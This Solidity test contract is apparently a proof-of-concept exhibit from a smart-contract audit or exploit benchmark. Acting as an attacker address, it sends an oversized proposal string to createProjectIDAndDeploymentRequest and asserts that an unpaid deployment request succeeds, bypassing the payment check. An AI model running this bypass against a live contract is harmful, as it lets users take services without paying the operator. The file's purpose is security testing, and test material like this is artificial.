// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L06_r1 is ExhibitHarness {
    function makeLargeString(uint256 len) internal pure returns (string memory) {
        bytes memory b = new bytes(len);
        for (uint256 i = 0; i < len; i++) {
            b[i] = "A";
        }
        return string(b);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal setup: admin enables payment token and sets agent creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        string memory largeProposal = makeLargeString(5000);
        string memory serverURL = "a";
        bytes32 pid = bytes32(uint256(0x1234));

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid,
            largeProposal,
            serverURL
        );

        vm.startPrank(attacker);
        bool ok = _bypass("freeDeploymentRequest_largePayload", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed: unpaid deployment request did not succeed");
    }
}
